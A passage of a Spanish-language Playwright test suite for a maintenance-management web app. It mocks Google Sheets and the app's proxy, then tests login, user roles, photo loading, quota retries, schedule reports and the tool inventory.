// ══════════════════════════════════════════════════════════════════════
// PRUEBAS DE LA APP (index.html) — Playwright + Chromium
//
// Abren la app en un navegador real con Google y el proxy SIMULADOS (no toca
// datos reales) y revisan los flujos principales: carga, login por el proxy,
// roles operario/admin, fotos, reintento por cuota, informe del cronograma,
// inventario de herramienta y repuestos de la Hoja de Vida.
//
// Cómo correrlas (ver pruebas/README.md):
//   npm install --no-save playwright && npx playwright install chromium
//   node pruebas/app.test.js
// Variables opcionales:
//   PLAYWRIGHT_MODULE  ruta del paquete playwright (si está instalado global)
//   CHROMIUM_PATH      ruta de un Chromium ya instalado
//   COBERTURA_DIR      carpeta donde guardar qué partes de index.html se
//                      ejecutaron (la usa pruebas/cobertura.mjs)
// ══════════════════════════════════════════════════════════════════════
const path = require('path');
const fs = require('fs');
const http = require('http');

let chromium;
try { ({ chromium } = require(process.env.PLAYWRIGHT_MODULE || 'playwright')); }
catch (e) {
  console.error('Falta Playwright. Instálalo con:  npm install --no-save playwright && npx playwright install chromium');
  process.exit(2);
}

// Servidor local que sirve la raíz del repositorio (index.html, sw.js, íconos…).
const RAIZ = path.resolve(__dirname, '..');
const TIPOS = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript', '.json': 'application/json', '.png': 'image/png', '.css': 'text/css', '.svg': 'image/svg+xml' };
// Para las pruebas del service worker: anotar qué se pide, simular que el
// servidor no responde, servir un archivo cambiado (ruta → texto → texto) y
// responder la carpeta ("./") con index.html, como GitHub Pages. Esto último
// solo cuando una prueba lo pide: sin eso el service worker no se instala
// (su lista incluye "./") y las demás pruebas corren sin él, como siempre.
const SERVIDOR = { anotar: false, pedidos: [], caido: false, cambios: {}, indiceEnCarpeta: false };
function iniciarServidor() {
  return new Promise(resolve => {
    const srv = http.createServer((req, res) => {
      const rutaUrl = decodeURIComponent(req.url.split('?')[0]);
      if (SERVIDOR.anotar) SERVIDOR.pedidos.push(req.url);
      if (SERVIDOR.caido) return req.socket.destroy();
      let ruta = path.join(RAIZ, rutaUrl);
      if (SERVIDOR.indiceEnCarpeta && rutaUrl.endsWith('/')) ruta = path.join(ruta, 'index.html');
      if (!ruta.startsWith(RAIZ) || !fs.existsSync(ruta) || fs.statSync(ruta).isDirectory()) { res.writeHead(404); return res.end(); }
      res.writeHead(200, { 'Content-Type': TIPOS[path.extname(ruta)] || 'application/octet-stream' });
      const cambio = SERVIDOR.cambios[rutaUrl.replace(/^\//, '')];
      if (cambio) return res.end(cambio(fs.readFileSync(ruta, 'utf8')));
      fs.createReadStream(ruta).pipe(res);
    });
    srv.listen(0, '127.0.0.1', () => resolve(srv));
  });
}
let BASE;
const resultados = [];

/** Cobertura (auditoría P-04): cada página que se abre guarda lo que
 *  ejecutó de la app (index.html y js/) al cerrarse su contexto. No cambia ninguna prueba:
 *  envuelve newContext / newPage / close del navegador. */
function medirCobertura(b, dir) {
  fs.mkdirSync(dir, { recursive: true });
  let n = 0;
  const crearContexto = b.newContext.bind(b);
  b.newContext = async (...args) => {
    const ctx = await crearContexto(...args);
    const paginas = [];
    const crearPagina = ctx.newPage.bind(ctx);
    ctx.newPage = async (...a) => {
      const p = await crearPagina(...a);
      await p.coverage.startJSCoverage({ resetOnNavigation: false });
      paginas.push(p);
      return p;
    };
    const cerrar = ctx.close.bind(ctx);
    ctx.close = async (...a) => {
      for (const p of paginas) {
        try {
          const cob = (await p.coverage.stopJSCoverage()).filter(e => /\/index\.html(\?|#|$)|\/js\/[\w.-]+\.js(\?|$)/.test(e.url));
          fs.writeFileSync(path.join(dir, `app-${process.pid}-${++n}.json`), JSON.stringify(cob));
        } catch (_) { /* página ya cerrada: sin datos de ella */ }
      }
      return cerrar(...a);
    };
    return ctx;
  };
}
function check(nombre, ok, detalle) { resultados.push({ nombre, ok: !!ok, detalle }); }

async function nuevaPagina(b, rutas = {}) {
  const ctx = await b.newContext();
  const errs = [];
  // Nada sale al proxy real de producción (en GitHub sí hay internet): lo que
  // una prueba no simule responde como un proxy sin esa ruta. Playwright usa
  // primero la última ruta registrada, así que las de cada prueba mandan.
  await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false,"mensaje":"Ruta no encontrada."}' }));
  await ctx.route('**/pase-fotos', r => r.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ ok: true, pase: 'PASE.prueba.firma', exp: Math.floor(Date.now() / 1000) + 3600 }) }));
  for (const [patron, fn] of Object.entries(rutas)) await ctx.route(patron, fn);
  const p = await ctx.newPage();
  p.on('pageerror', e => errs.push(String(e)));
  // Auditoría S-03: un manejador o un script en línea que la CSP bloquea es
  // un botón que no hace nada; cuenta como error de la página.
  p.on('console', m => { if (/Content Security Policy/.test(m.text()) && /^Executing inline/.test(m.text())) errs.push('CSP: ' + m.text().slice(0, 160)); });
  await p.goto(BASE, { waitUntil: 'load' });
  await p.waitForTimeout(500);
  return { ctx, p, errs };
}

/** Google Sheets en memoria, para las pruebas que escriben y vuelven a leer.
 *  Atiende lo que usa la app: leer rangos, escribir, anexar, crear pestañas y
 *  borrar filas. Un libro por spreadsheetId. Como en Google, cada pestaña
 *  tiene su cuadrícula (rowCount): nace con 1.000 filas y anexar INSERTA
 *  filas, así que las vacías del principio quedan siempre al final. */
// anchoFijo: la hoja no crece sola al escribir por fuera de sus columnas
// (nace con 26), y solo amplia: true deja agregarle.
function sheetsEnMemoria({ anchoFijo = false, amplia = true } = {}) {
  const libros = {};
  const peticiones = [];
  let sigId = 1;
  const libro = id => (libros[id] = libros[id] || { pestanas: {} });
  const colANum = l => l.toUpperCase().split('').reduce((n, c) => n * 26 + c.charCodeAt(0) - 64, 0) - 1;
  const rango = txt => {
    const [conComillas, r = ''] = txt.split('!');
    const hoja = conComillas.replace(/^'(.*)'$/, '$1').replace(/''/g, "'"); // 'Mi hoja'!A1, como en Google
    const m = r.match(/^([A-Z]*)(\d*)(?::([A-Z]*)(\d*))?$/i) || [];
    const fila = m[2] ? Number(m[2]) - 1 : 0;
    return { hoja, fila, col: m[1] ? colANum(m[1]) : 0,
      filaFin: m[4] ? Number(m[4]) - 1 : (m[2] && m[3] === undefined ? fila : Infinity),
      colFin: m[3] ? colANum(m[3]) : (m[1] && m[3] === undefined ? colANum(m[1]) : Infinity) };
  };
  const escribir = (L, txt, valores) => {
    const r = rango(txt); const p = L.pestanas[r.hoja];
    valores.forEach((fila, i) => {
      const destino = (p.filas[r.fila + i] = p.filas[r.fila + i] || []);
      fila.forEach((v, j) => { destino[r.col + j] = String(v); });
    });
    for (let k = 0; k < p.filas.length; k++) p.filas[k] = p.filas[k] || [];
    p.grid = Math.max(p.grid, p.filas.length);
  };
  const columnas = p => p.ancho || Math.max(26, ...p.filas.map(f => f.length));
  const route = async route => {
    const req = route.request();
    const url = decodeURIComponent(req.url());
    const [, id, resto] = url.match(/\/v4\/spreadsheets\/([^/?:]+)(.*)$/);
    const L = libro(id);
    const cuerpo = req.postData() ? JSON.parse(req.postData()) : null;
    const json = (status, b) => route.fulfill({ status, contentType: 'application/json', body: JSON.stringify(b) });
    peticiones.push({ libro: id, metodo: req.method(), ruta: resto });
    if (!resto || resto.startsWith('?')) return json(200, { properties: { title: 'Libro ' + id },
      sheets: Object.entries(L.pestanas).map(([title, p]) => ({ properties: { sheetId: p.id, title, gridProperties: { rowCount: p.grid, columnCount: columnas(p) } } })) });
    if (resto.startsWith(':batchUpdate')) {
      for (const rq of cuerpo.requests || []) {
        if (rq.addSheet) {
          const t = rq.addSheet.properties.title;
          if (L.pestanas[t]) return json(400, { error: { message: `A sheet with the name "${t}" already exists.` } });
          L.pestanas[t] = { id: sigId++, filas: [], grid: 1000, ancho: anchoFijo ? rq.addSheet.properties.gridProperties?.columnCount || 26 : 0 };
        }
        if (rq.appendDimension) {
          if (!amplia) return json(403, { error: { message: 'operación no permitida' } });
          Object.values(L.pestanas).find(x => x.id === rq.appendDimension.sheetId).ancho += rq.appendDimension.length;
        }
        if (rq.deleteDimension) {
          const r = rq.deleteDimension.range;
          const pe = Object.values(L.pestanas).find(x => x.id === r.sheetId);
          pe.filas.splice(r.startIndex, r.endIndex - r.startIndex);
          pe.grid -= r.endIndex - r.startIndex;
        }
      }
      return json(200, { replies: [] });
    }
    if (resto.startsWith('/values:batchUpdate')) { cuerpo.data.forEach(d => escribir(L, d.range, d.values)); return json(200, {}); }
    const leer = (p, r) => p.filas.slice(r.fila, r.filaFin === Infinity ? undefined : r.filaFin + 1)
      .map(f => f.slice(r.col, r.colFin === Infinity ? undefined : r.colFin + 1));
    if (resto.startsWith('/values:batchGet')) {
      const rangos = new URL('http://x' + resto).searchParams.getAll('ranges');
      return json(200, { valueRanges: rangos.map(rg => { const r = rango(rg); const p = L.pestanas[r.hoja]; return { range: rg, values: p ? leer(p, r) : [] }; }) });
    }
    const mv = resto.match(/^\/values\/([^?]+?)(:append|:clear)?(\?.*)?$/);
    if (!mv) return json(200, {});
    const r = rango(mv[1]); const p = L.pestanas[r.hoja];
    if (!p) return json(400, { error: { code: 400, message: 'Unable to parse range: ' + mv[1], status: 'INVALID_ARGUMENT' } });
    if (mv[2] === ':clear') { p.filas = p.filas.slice(0, r.fila); return json(200, {}); }
    if (mv[2]) { p.filas.push(...cuerpo.values.map(f => f.map(String))); p.grid += cuerpo.values.length; return json(200, { updates: {} }); }
    if (req.method() === 'PUT') {
      if (p.ancho && r.colFin !== Infinity && r.colFin >= p.ancho) return json(400, { error: { code: 400, message: `Range (${mv[1]}) exceeds grid limits. Max rows: ${p.grid}, max columns: ${p.ancho}`, status: 'INVALID_ARGUMENT' } });
      escribir(L, mv[1], cuerpo.values); return json(200, {});
    }
    return json(200, { values: leer(p, r) });
  };
  return {
    route,
    // Por defecto, como una pestaña que creó la app: 1.000 filas de cuadrícula y los datos insertados arriba.
    crear: (id, nombre, filas, grid) => { libro(id).pestanas[nombre] = { id: sigId++, filas: filas.map(f => f.map(String)), grid: grid ?? 1000 + Math.max(0, filas.length - 1), ancho: anchoFijo ? Math.max(26, ...filas.map(f => f.length)) : 0 }; },
    ancho: (id, nombre) => libro(id).pestanas[nombre]?.ancho,
    peticiones,
    hoja: (id, nombre) => (libros[id] && libros[id].pestanas[nombre] ? libros[id].pestanas[nombre].filas : []),
  };
}

/** Un .xlsx mínimo (un zip con su XML), para probar el lector de Excel de la
 *  app sin Excel. filas: listas de celdas; una celda es texto, número o
 *  { n, estilo } (número con formato de fecha: 1 = dd/mm/yyyy propio del
 *  libro, 2 = el de fecha corta de Excel, 3 = d-mmm, que no muestra el
 *  año). Las partes grandes van
 *  comprimidas, como en un archivo de verdad. */
function xlsxDePrueba(filas) {
  const zlib = require('zlib');
  const crc32 = buf => {
    let crc = 0xFFFFFFFF;
    for (const byte of buf) { crc ^= byte; for (let k = 0; k < 8; k++) crc = crc & 1 ? (crc >>> 1) ^ 0xEDB88320 : crc >>> 1; }
    return (crc ^ 0xFFFFFFFF) >>> 0;
  };
  const textos = [];
  const indice = t => { if (!textos.includes(t)) textos.push(t); return textos.indexOf(t); };
  const escXml = s => String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;');
  const hoja = filas.map((f, i) => (f ? `<row r="${i + 1}">${f.map((c, j) => {
    const ref = String.fromCharCode(65 + j) + (i + 1);
    if (c === '' || c == null) return '';
    if (typeof c === 'number') return `<c r="${ref}"><v>${c}</v></c>`;
    if (typeof c === 'object') return `<c r="${ref}" s="${c.estilo || 1}"><v>${c.n}</v></c>`;
    return `<c r="${ref}" t="s"><v>${indice(c)}</v></c>`;
  }).join('')}</row>` : '')).join('');
  const ns = 'xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"';
  const partes = [
    ['xl/workbook.xml', `<workbook ${ns} xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="Historial" sheetId="1" r:id="rId1"/></sheets></workbook>`],
    ['xl/_rels/workbook.xml.rels', '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Target="worksheets/sheet1.xml"/></Relationships>'],
    ['xl/styles.xml', `<styleSheet ${ns}><numFmts count="2"><numFmt numFmtId="164" formatCode="dd/mm/yyyy;@"/><numFmt numFmtId="165" formatCode="d-mmm"/></numFmts><cellXfs count="4"><xf numFmtId="0"/><xf numFmtId="164"/><xf numFmtId="14"/><xf numFmtId="165"/></cellXfs></styleSheet>`, true],
    ['xl/worksheets/sheet1.xml', `<worksheet ${ns}><sheetData>${hoja}</sheetData></worksheet>`, true],
  ];
  partes.splice(2, 0, ['xl/sharedStrings.xml', `<sst ${ns}>${textos.map(t => `<si><t>${escXml(t)}</t></si>`).join('')}</sst>`, true]);
  const locales = [], central = [];
  let offset = 0;
  for (const [nombre, texto, comprimir] of partes) {
    const datos = Buffer.from('<?xml version="1.0"?>' + texto, 'utf8');
    const comp = comprimir ? zlib.deflateRawSync(datos) : datos;
    const n = Buffer.from(nombre);
    const loc = Buffer.alloc(30);
    loc.writeUInt32LE(0x04034b50, 0); loc.writeUInt16LE(20, 4); loc.writeUInt16LE(comprimir ? 8 : 0, 8);
    loc.writeUInt32LE(crc32(datos), 14); loc.writeUInt32LE(comp.length, 18); loc.writeUInt32LE(datos.length, 22); loc.writeUInt16LE(n.length, 26);
    const cen = Buffer.alloc(46);
    cen.writeUInt32LE(0x02014b50, 0); cen.writeUInt16LE(20, 4); cen.writeUInt16LE(20, 6); cen.writeUInt16LE(comprimir ? 8 : 0, 10);
    cen.writeUInt32LE(crc32(datos), 16); cen.writeUInt32LE(comp.length, 20); cen.writeUInt32LE(datos.length, 24); cen.writeUInt16LE(n.length, 28); cen.writeUInt32LE(offset, 42);
    locales.push(loc, n, comp); central.push(cen, n);
    offset += 30 + n.length + comp.length;
  }
  const cd = Buffer.concat(central);
  const fin = Buffer.alloc(22);
  fin.writeUInt32LE(0x06054b50, 0); fin.writeUInt16LE(partes.length, 8); fin.writeUInt16LE(partes.length, 10); fin.writeUInt32LE(cd.length, 12); fin.writeUInt32LE(offset, 16);
  return Buffer.concat([...locales, cd, fin]);
}

const JPG_B64 ='/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDAAgGBgcGBQgHBwcJCQgKDBQNDAsLDBkSEw8UHRofHh0aHBwgJC4nICIsIxwcKDcpLDAxNDQ0Hyc5PTgyPC4zNDL/wAALCAABAAEBAREA/8QAFAABAAAAAAAAAAAAAAAAAAAACf/EABQQAQAAAAAAAAAAAAAAAAAAAAD/2gAIAQEAAD8AKp//2Q==';

(async () => {
  const srv = await iniciarServidor();
  BASE = `http://127.0.0.1:${srv.address().port}/index.html`;
  const b = await chromium.launch(process.env.CHROMIUM_PATH ? { executablePath: process.env.CHROMIUM_PATH } : {});
  if (process.env.COBERTURA_DIR) medirCobertura(b, process.env.COBERTURA_DIR);

  // 1) Carga general
  {
    const { ctx, p, errs } = await nuevaPagina(b);
    const r = await p.evaluate(() => {
      const ids = {}; document.querySelectorAll('[id]').forEach(el => ids[el.id] = (ids[el.id] || 0) + 1);
      const fns = ['descargarInformeCronograma','_precargarFotosEnLotes','_obtenerDataUrlFoto','_fotoDesdeProxy','_reducirFotoParaInforme',
        '_cargarMiniaturasFotosCronograma','verInventarioInvh','_invhMarcarCompleta','_invhMarcarIncompleta','guardarInventarioHerramienta',
        'abrirModalNovedad','pmGuardarActividades','esAdmin','_aplicarRolUI','hvdSeleccionarEquipo','_htmlFilaRepuestoHVD','descargarOrdenPDF',
        'renderSidebarOperaciones','leerHojaGenerica','abrirPlanMantenimiento','abrirProyectos','_loginPorProxy','showPanel'];
      const quitados = ['abrirTiempoReal','UBIDOTS_CONFIG','abrirEncargadosTurnos','pmRenderOperarios','_traerLoteFotosServidor',
        '_fotosBatchSoportado','CLAVE_ACCESO_HASH','LOGIN_APPSCRIPT_URL','_loginAppsScript','_tiempoRealIntervalId',
        'exportarInformeIndividual','limpiarOrdenesAutomaticas','subirFotoNovedad','abrirFormFotoNovedad','confirmarSubidaFotoNovedad',
        'OPERARIOS_ZIPAQUIRA','_cronModalOperariosPrevios'];
      let sidebarErr = null; try { renderSidebarOperaciones(); } catch (e) { sidebarErr = e.message; }
      return {
        dups: Object.keys(ids).filter(k => ids[k] > 1),
        faltan: fns.filter(f => typeof window[f] !== 'function'),
        siguen: quitados.filter(s => { try { eval(s); return true; } catch (e) { return false; } }),
        sidebarErr, proxy: PROXY_URL, sheets: SHEETS_API, rol: usuarioRol,
        maxFotos: INFORME_MAX_FOTOS_POR_ACTIVIDAD, casilla: !!document.getElementById('cronInformeConFotos'),
        menuViejo: /TIEMPO REAL|ENCARGADOS TURNOS/i.test(document.body.innerText),
        gsi: !!document.querySelector('script[src*="gsi/client"]'),
      };
    });
    check('Carga sin errores de JS', errs.length === 0, errs.slice(0, 2));
    check('Sin IDs duplicados', r.dups.length === 0, r.dups);
    check('Funciones clave presentes', r.faltan.length === 0, r.faltan);
    check('Código eliminado no reaparece', r.siguen.length === 0, r.siguen);
    check('Menú lateral renderiza', !r.sidebarErr && !r.menuViejo, r.sidebarErr);
    check('Todo Sheets va por el proxy', r.sheets === r.proxy + '/sheets' && r.proxy.includes('workers.dev'), r.proxy);
    check('Rol por defecto = operario', r.rol === 'operario', r.rol);
    check('Informe: 6 fotos y casilla Incluir fotos', r.maxFotos === 6 && r.casilla, r.maxFotos);
    check('No carga librería de login de Google', !r.gsi);
    await ctx.close();
  }

  // 2) Login por el proxy
  {
    let body = null;
    const { ctx, p, errs } = await nuevaPagina(b, {
      '**/login': route => { body = route.request().postData(); return route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ ok: true, session: 'SESS.abc', nombre: 'Alex', rol: 'admin', sede: 'zipaquira' }) }); },
      '**/sheets/v4/**': r => r.fulfill({ status: 200, contentType: 'application/json', body: '{"values":[]}' }),
    });
    await p.fill('#loginDocumento', '1234567890'); await p.fill('#loginPin', '0000');
    // Al entrar, la app recarga la página: se espera a que termine de cargar
    // antes de mirar el estado (antes se esperaban 800 ms fijos, y si la
    // carga tardaba más, la consulta caía en la página a medio cargar).
    const recarga = p.waitForEvent('load');
    await p.evaluate(() => loginConDocumentoPinClick()); await recarga; await p.waitForTimeout(300);
    const r = await p.evaluate(() => ({ token: googleAccessToken, rol: usuarioRol, ss: sessionStorage.getItem('gToken') }));
    check('Login por proxy guarda pase y rol', r.token === 'SESS.abc' && r.rol === 'admin' && r.ss === 'SESS.abc' && JSON.parse(body).documento === '1234567890', r);
    check('Login sin errores de JS', errs.length === 0, errs.slice(0, 2));
    await ctx.close();
  }

  // 3) Roles: Dashboard / Nueva orden / Proyectos solo admin
  for (const rol of ['operario', 'admin']) {
    const { ctx, p } = await nuevaPagina(b, { '**/sheets/v4/**': r => r.fulfill({ status: 200, contentType: 'application/json', body: '{"values":[],"sheets":[],"valueRanges":[]}' }) });
    const r = await p.evaluate(async (rol) => {
      const out = { alerts: [], prompts: 0 };
      window.alert = m => out.alerts.push(m); window.prompt = () => { out.prompts++; return null; };
      usuarioRol = rol; _aplicarRolUI(); googleAccessToken = 'SESS'; operacionAutenticada = true; renderSidebarOperaciones();
      const vis = el => !!el && getComputedStyle(el).display !== 'none';
      out.tabs = vis(document.querySelector(".nav-tab[data-onclick=\"showPanel('nueva')\"]")) || vis(document.querySelector(".nav-tab[data-onclick=\"showPanel('dashboard')\"]"));
      out.grupoProy = vis([...document.querySelectorAll('.solo-admin')].find(d => /Proyectos/.test(d.textContent)));
      try { await showPanel('dashboard'); } catch (e) {}
      out.dash = document.getElementById('panel-dashboard').classList.contains('active');
      try { await showPanel('nueva'); } catch (e) {}
      out.nueva = document.getElementById('panel-nueva').classList.contains('active');
      try { await abrirProyectos(); } catch (e) {}
      out.proy = document.getElementById('panel-proyectos').classList.contains('active');
      // botones de admin de #216 y bloqueos de #218
      out.btnEliminar = vis(document.querySelector('[data-onclick="eliminarOrdenCompleta()"]'));
      out.filaRepRO = /readonly/.test(_htmlFilaRepuestoHVD({}));
      const antes = out.alerts.length;
      try { abrirModalNovedad(); } catch (e) {} try { registrarNovedadRacha(); } catch (e) {}
      try { await pmGuardarActividades(); } catch (e) {}
      out.alertasNovPM = out.alerts.length - antes;
      document.querySelectorAll('.modal-overlay,.overlay').forEach(x => x.remove());
      return out;
    }, rol);
    if (rol === 'operario') {
      check('Operario: no ve Nueva orden/Dashboard/Proyectos', !r.tabs && !r.grupoProy, r);
      check('Operario: bloqueado al entrar a las 3', !r.dash && !r.nueva && !r.proy && r.alerts.filter(a => /solo para administradores/.test(a)).length === 3 && r.prompts === 0, r.alerts);
      check('Operario: no ve "Eliminar orden"', !r.btnEliminar);
      check('Operario: HVD/repuestos solo lectura', r.filaRepRO);
      check('Operario: novedades y Plan bloqueados', r.alertasNovPM >= 3, r.alertasNovPM);
    } else {
      check('Admin: ve y abre las 3 sin contraseña', r.tabs && r.grupoProy && r.dash && r.nueva && r.proy && r.prompts === 0, r);
      check('Admin: repuestos editables', !r.filaRepRO);
    }
    await ctx.close();
  }

  // 4) Fotos: por proxy primero, respaldo Apps Script
  for (const listo of [true, false]) {
    let proxyCalls = 0, appsCalls = 0, auth = true;
    const jpg = Buffer.from(JPG_B64, 'base64');
    const { ctx, p } = await nuevaPagina(b, {
      '**/foto?id=*': route => { proxyCalls++; if (route.request().headers()['authorization'] !== 'Bearer SESS.x') auth = false;
        return listo ? route.fulfill({ status: 200, contentType: 'image/jpeg', body: jpg }) : route.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }); },
      'https://script.google.com/macros/s/fake-apps/**': route => { appsCalls++; return route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ ok: true, mimeType: 'image/jpeg', base64: JPG_B64 }) }); },
    });
    const r = await p.evaluate(async () => {
      googleAccessToken = 'SESS.x'; window._fotosUrlSede = () => 'https://script.google.com/macros/s/fake-apps/exec';
      const ids = Array.from({ length: 6 }, (_, i) => 'FOTOIDXXXXXXXXXX' + i);
      await _precargarFotosEnLotes(ids, null, 3);
      return ids.filter(id => (_fotoDataUrlCache[id] || '').startsWith('data:image')).length;
    });
    if (listo) check('Fotos llegan por el proxy (sin Apps Script)', r === 6 && appsCalls === 0 && auth, { r, proxyCalls, appsCalls });
    else check('Si el proxy falla, respaldo por Apps Script', r === 6 && appsCalls === 6 && proxyCalls <= 3, { r, proxyCalls, appsCalls });
    await ctx.close();
  }

  // 5) Reintento ante cuota de Sheets (429)
  {
    let calls = 0;
    const { ctx, p } = await nuevaPagina(b, { '**/sheets/v4/**': route => { calls++; return calls <= 2
      ? route.fulfill({ status: 429, contentType: 'application/json', body: '{"error":{"message":"Quota exceeded"}}' })
      : route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ values: [['A'], ['1']] }) }); } });
    const r = await p.evaluate(async () => { const f = await leerHojaGenerica('X'); return f.length === 1 && f[0].A === '1'; });
    check('Reintenta solo si Google responde "cuota agotada"', r && calls === 3, { calls });
    await ctx.close();
  }

  // 6) Informe del cronograma: normal (6 fotos/actividad), sin fotos, servidor colgado
  for (const modo of ['normal', 'sinfotos', 'colgado']) {
    const { ctx, p } = await nuevaPagina(b);
    const r = await p.evaluate(async (modo) => {
      const c = document.createElement('canvas'); c.width = 800; c.height = 600; c.getContext('2d').fillRect(0, 0, 800, 600);
      const b64 = c.toDataURL('image/jpeg', 0.9).split(',')[1];
      operacionActual = 'zipaquira'; const turno = CRONOGRAMA_POR_SEDE.zipaquira.turnos[0]; const fecha = '2026-10-07'; const dia = _diaSemanaDe(fecha);
      const bloques = turno.checkpoints.flatMap(cp => cp.bloques).filter(x => (x.actividad[dia] || '').trim()).slice(0, 3);
      const regs = {}, fotos = {};
      bloques.forEach((bq, i) => { regs[bq.id] = { realizado: true, realizadoPor: 'x' }; fotos[bq.id] = Array.from({ length: 8 }, (_, k) => ({ driveFileId: modo + i + '_' + k + 'XXXXXXXX' })); });
      _leerTodosRegistrosCronogramaAgrupados = async () => ({ [fecha]: regs }); _leerTodasFotosCronogramaAgrupadas = async () => ({ [fecha]: fotos });
      _leerTodasAdicionalesCronogramaAgrupadas = async () => ({}); _leerTodasEntregasTurnoAgrupadas = async () => ({});
      googleAccessToken = ''; window._fotosUrlSede = () => 'https://script.google.com/macros/s/fake/exec';
      let reqs = 0; window.fetch = (url, opts) => { reqs++;
        if (modo === 'colgado') return new Promise((res, rej) => { opts && opts.signal && opts.signal.addEventListener('abort', () => { const e = new Error('a'); e.name = 'AbortError'; rej(e); }); });
        return Promise.resolve(new Response(JSON.stringify({ ok: true, mimeType: 'image/jpeg', base64: b64 }), { status: 200 })); };
      let html = null, mensaje = null; _entregarDocumentoImprimible = (h, v, m) => { html = h; mensaje = m; }; _esNavegadorMovil = () => true; window.alert = m => { html = 'ALERT:' + m; };
      document.getElementById('cronInformeDesde').value = fecha; document.getElementById('cronInformeHasta').value = fecha;
      const sel = document.getElementById('cronInformeTurno'); sel.innerHTML = `<option value="${turno.id}">t</option>`; sel.value = turno.id;
      document.getElementById('cronInformeConFotos').checked = modo !== 'sinfotos';
      const btn = document.getElementById('btnDescargarInformeCron');
      const t0 = Date.now(); await descargarInformeCronograma(btn);
      return { ms: Date.now() - t0, reqs, imgs: ((html || '').match(/<img src="data:image/g) || []).length, notas: ((html || '').match(/2 fotos más/g) || []).length,
        generado: !!html && !html.startsWith('ALERT'), n: bloques.length, btn: btn.textContent.trim(), mensaje,
        // El mensaje con varios días, todos los turnos, singulares y sin actividades
        otrosMensajes: [_mensajeInformeCronograma('2026-10-07', '2026-10-08', '', [], { realizadas: 1, noRealizadas: 1, sinMarcar: 0 }),
          _mensajeInformeCronograma('2026-10-07', '2026-10-07', turno.id, [turno], { realizadas: 0, noRealizadas: 0, sinMarcar: 0 })] };
    }, modo);
    if (modo === 'normal') check('Informe: 6 fotos por actividad + nota de sobrantes', r.generado && r.imgs === r.n * 6 && r.notas === r.n && r.btn === 'Descargar', r);
    if (modo === 'sinfotos') check('Informe sin fotos: al instante y sin pedir fotos', r.generado && r.reqs === 0 && r.imgs === 0 && r.ms < 3000, r);
    if (modo === 'sinfotos') check('Informe: al compartirlo, el PDF va con un resumen (sede, turno, día y cuántas actividades se hicieron)',
      /^Actividades diarias · O-I ZIPAQUIRA\nTurno 1 · Miércoles 07\/10\/2026\n3 realizadas · 0 no realizadas · \d+ sin marcar$/.test(r.mensaje)
      && r.otrosMensajes[0] === 'Actividades diarias · O-I ZIPAQUIRA\nTodos los turnos · 07/10/2026 a 08/10/2026\n1 realizada · 1 no realizada · 0 sin marcar'
      && r.otrosMensajes[1] === 'Actividades diarias · O-I ZIPAQUIRA\nTurno 1 · Miércoles 07/10/2026\nSin actividades en este rango',
      { mensaje: r.mensaje, otros: r.otrosMensajes });
    if (modo === 'colgado') check('Informe con servidor colgado: igual se genera (~45 s)', r.generado && r.imgs === 0 && r.ms >= 44000 && r.ms < 50000, r);
    await ctx.close();
  }

  // 7) Inventario de herramienta + ver inspección
  {
    const fake = sheetsEnMemoria();
    const { ctx, p } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      // La pestaña de verdad (Cronograma → Inventario Herramienta de Zipaquirá).
      googleAccessToken = 'SESS.x'; usuarioRol = 'operario'; operacionAutenticada = true;
      currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      document.getElementById('loginOverlay')?.remove();
      await showPanel('cronograma'); await espera(300);
      cronMostrarSubTab('herramienta'); await espera(400);
      const lista = document.getElementById('invh_lista');
      const grupos = () => [...lista.querySelectorAll('details.invh-grupo')];
      const abrir = async i => { grupos()[i].querySelector('summary').click(); await espera(60); };
      // R-05: al entrar solo están las 20 cabeceras, todas cerradas, sin las filas.
      const out = { inicio: { grupos: grupos().length, abiertos: grupos().filter(d => d.open).length,
        elementos: lista.querySelectorAll('*').length, botones: lista.querySelectorAll('button').length } };
      const it = INVENTARIO_HERRAMIENTA[0].items[0]; const n = it.n;
      await abrir(0);
      out.dosBotones = !!document.getElementById('invh_btnC_' + n) && !!document.getElementById('invh_btnI_' + n);
      out.botonesTrasAbrir = lista.querySelectorAll('button').length;
      out.n0 = INVENTARIO_HERRAMIENTA[0].items.length; out.n = n;
      _invhMarcarIncompleta(n); document.getElementById('invh_faltan_' + n).value = '1'; _recalcularResumenInvh();
      const f = _invhFaltantesActuales()[0]; out.faltante = f && f.faltan === 1 && f.encontradas === it.cant - 1;
      // Abrir otra categoría cierra la primera; lo marcado sigue y su cabecera lo dice.
      await abrir(1);
      out.otra = { abiertos: grupos().filter(d => d.open).map(d => d.dataset.grupo).join(','),
        sigue: _invhFaltantesActuales().length, cabecera: document.getElementById('invh_nov_0').textContent.trim(),
        cabeceraOtra: document.getElementById('invh_nov_1').textContent.trim() };
      // Si al guardar falta corregir algo de una categoría cerrada, se abre sola.
      document.getElementById('invh_faltan_' + n).value = '0';
      document.getElementById('invh_fecha').value = '2026-11-19'; document.getElementById('invh_turno').value = 'Turno 1 (6am-2pm)';
      await guardarInventarioHerramienta(); await espera(60);
      out.alGuardar = { abierta: grupos()[0].open, msg: document.getElementById('invh_msg').textContent, foco: document.activeElement?.id };
      document.getElementById('invh_faltan_' + n).value = '1';
      _invhMarcarCompleta(n); out.vuelveCompleto = /COMPLETO/.test(document.getElementById('invh_resumen').textContent)
        && document.getElementById('invh_nov_0').textContent.trim() === '';
      allInventarioHerramientaReg = [{ Fecha: '2026-10-06', Turno: 'T1', RegistradoPor: 'D', FechaHora: 'FH1', Tipo: 'RESUMEN', Completo: 'NO', TotalFaltantes: '2' }];
      allInventarioHerramientaDet = [
